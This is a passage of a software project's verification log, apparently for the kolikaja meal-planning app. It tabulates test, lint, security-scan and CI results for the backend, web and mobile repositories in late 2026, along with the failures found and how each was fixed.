| 2026-11-28 | Mobile repositories pushed (first commit set directly to `main`, D-11) | kolikaja-android full run https://github.com/madarlevi/kolikaja-android/actions/runs/46130434700 and kolikaja-ios full run https://github.com/madarlevi/kolikaja-ios/actions/runs/46130436654: PASS (contract download from the v0.1.0 release, checksum, regenerated clients identical to the committed ones, `swift build` of the Swift package on macOS, gitleaks, actionlint). Their first push runs had gitleaks fail on the first-push range only; details in their `docs/PROGRESS.md`. |
| 2026-11-28 | Session 3 local checks (Go 1.27.4, apps/api) | PASS: gofmt, go vet, go test ./... (unit), golangci-lint v2.15.0 0 issues, gosec v2.30.0 0 issues (`-exclude-dir=tmp`), govulncheck v1.10.0 no vulnerabilities, authorization matrix 112/112, actionlint v1.7.12. |
| 2026-11-28 | Session 3 database tests on PostgreSQL 17 (embedded-postgres v1.34.0, local helper in git-ignored `apps/api/tmp`) | PASS: `go test -p 1 ./tests/...` – integration, 17 `TestAuthz_*` + extra writer cases, 19 flow tests. |
| 2026-11-28 | Session 3 container-equivalent smoke test (local binaries, Compose environment variables, `*_FILE` secrets) | PASS: secrets generated then kept, `migrate up` to 15, health probe subcommand, register, `demo-data` (idempotent), `promote`, login, today/week, rating 201, `/meta`, security headers; injection payload harness with writes against the running API: PASS, 0 responses ≥ 500; no secret, password or token in the API log. |
| 2026-11-28 | `docker compose config` | NOT RUN locally: the Compose plugin is not installed (D-01); YAML parsed and checked with PyYAML; CI runs it. |
| 2026-11-28 | `security-reviewer` on the session 3 backend | 0 critical, 0 high, 5 medium, 10 low, 7 info; all medium/low fixed, info recorded (T-53). |
| 2026-11-28 | `legal-auditor` on the session 3 changes | 1 high, 3 medium, 6 low; fixed except the CI licence policy (T-53). |
| 2026-11-28 | CI on PR #3, first push (58215e9): https://github.com/madarlevi/kolikaja/actions/runs/46150052887 | Docker image + Compose smoke test, database tests, Go, Semgrep, CodeQL, gitleaks, dependency review, contract: PASS. FAIL: actionlint (shellcheck SC2016 in the new log check; local actionlint had no shellcheck), code-scanning gate (CodeQL `go/clear-text-logging` on logging the config struct, `go/incorrect-integer-conversion` on `DB_MAX_CONNS`), ZAP (2 warnings that do not apply to a JSON API). All fixed in the next commit. |
| 2026-11-28 | CI on PR #3, fixed commit: https://github.com/madarlevi/kolikaja/actions/runs/46150503881 | PASS: 13 jobs green (actionlint, OpenAPI + matrix, Go, database tests incl. 17 `TestAuthz_*` and flow tests on PostgreSQL 17, gitleaks, Semgrep, CodeQL Go, code-scanning gate, dependency review, **Docker image build + `docker compose up` without `.env` + smoke test + hardening checks + payload harness + log check + restart check**, **ZAP baseline**), 2 skipped (web, CodeQL JS). |
| 2026-11-28 | PR #3 squash-merged as c407249 | Session 3 backend, Compose start and README on `main`. |
| 2026-11-28 | kolikaja-android PR #2 (Android MVP), final CI run https://github.com/madarlevi/kolikaja-android/actions/runs/46174171402 | PASS: ktlint, detekt, unit tests (incl. MockWebServer refresh test), debug APK, unsigned R8 release build; debug APK artifact uploaded. Squash-merged as f4277b9. |
| 2026-11-29 | Session 4 local checks after the review fixes, apps/api (Go 1.27.4) | PASS: gofmt, go vet, go test ./... (unit, incl. web app handler, CSRF/Origin/cookie-name and `AUTH_COOKIE_SECURE` tests), golangci-lint v2.15.0 0 issues, gosec v2.30.0 0 issues, govulncheck v1.10.0 no vulnerabilities, Redocly 2.84.0 valid, authorization matrix 113/113, actionlint v1.7.12. |
| 2026-11-29 | Session 4 database tests on PostgreSQL 17 (embedded, local), after the review fixes | PASS: `go test -p 1 -count=1 ./tests/...` – integration, security, 44 `TestAuthz_*` (27 new; API-key rows also in the session 3 menu and meal tests; suspended administrator, revocation on leave/delete, invitation edge cases), flow tests incl. web cookie session/CSRF (other session, Origin = Host, other port)/rotation/logout (no CSRF, cross-site), API-key import idempotency, admin menu editing, per-key rate limit. |
| 2026-11-29 | Session 4 web checks (Node 24.13.1, apps/web), after the review and legal fixes | PASS: `npm audit --audit-level=high` 0 vulnerabilities, `npm run lint` 0 warnings, `npm run typecheck`, `npm run test` 26/26, `npm run build` (licences file: 92 packages, `LICENSE.txt` copied), client regenerated from the contract (the CI step compares it). |
| 2026-11-29 | Session 4 local end-to-end check (re-run after the review fixes): real `api`, `migrate`, `admin` binaries + PostgreSQL 17 + built web app on one port | PASS 26/26: web index with CSP, SPA fallback, immutable assets, licences file, JSON 404 under `/api`, API CSP unchanged, register, demo data, web login (no token in body), cookie names/paths, cookie session, CSRF and foreign-Origin refusals, API key created through the web session, import created then updated idempotently, imported menu visible, key refused on `/me`, refresh rotation, logout. Docker image and Compose: verified by CI only (D-01). |
| 2026-11-29 | Session 4 CI on PR #5, commit 59fea17: https://github.com/madarlevi/kolikaja/actions/runs/46253064402 | PASS, all 15 checks: Go, database tests (PostgreSQL 17), contract + authorization matrix, web (audit, lint, typecheck, test, build, generated client), Docker image + Compose smoke test (web root, CSP, SPA fallback, licences, `LICENSE.txt`, cookie login + CSRF, API-key import twice, restart with kept volumes), OWASP ZAP baseline on the web root, Semgrep, gitleaks, CodeQL Go + JavaScript, dependency review, security gate, actionlint. Earlier runs on the PR failed and were fixed: smoke-test SIGPIPE and rerun, Semgrep SQL constant and cookie rules, gitleaks false positives (`.gitleaksignore`), CodeQL sanitizer regex in `licenses.mjs`, ZAP warnings from the bundle (T-62). |
| 2026-12-22 | Go 1.27.5 local checks (apps/api, T-78) | PASS: gofmt, go vet, go test ./... (unit), govulncheck v1.10.0 no vulnerabilities (go1.27.4: 6 reachable standard-library vulnerabilities). |
| 2026-12-22 | Dependabot updates of 2026-12 combined (T-79), local checks | PASS: apps/api gofmt, go vet, go test ./... (18 packages), govulncheck v1.10.0 no vulnerabilities; apps/web `npm ci`, `npm audit --audit-level=high` 0 vulnerabilities, lint, typecheck, 102/102 tests, build (88 packages in the licence file). |
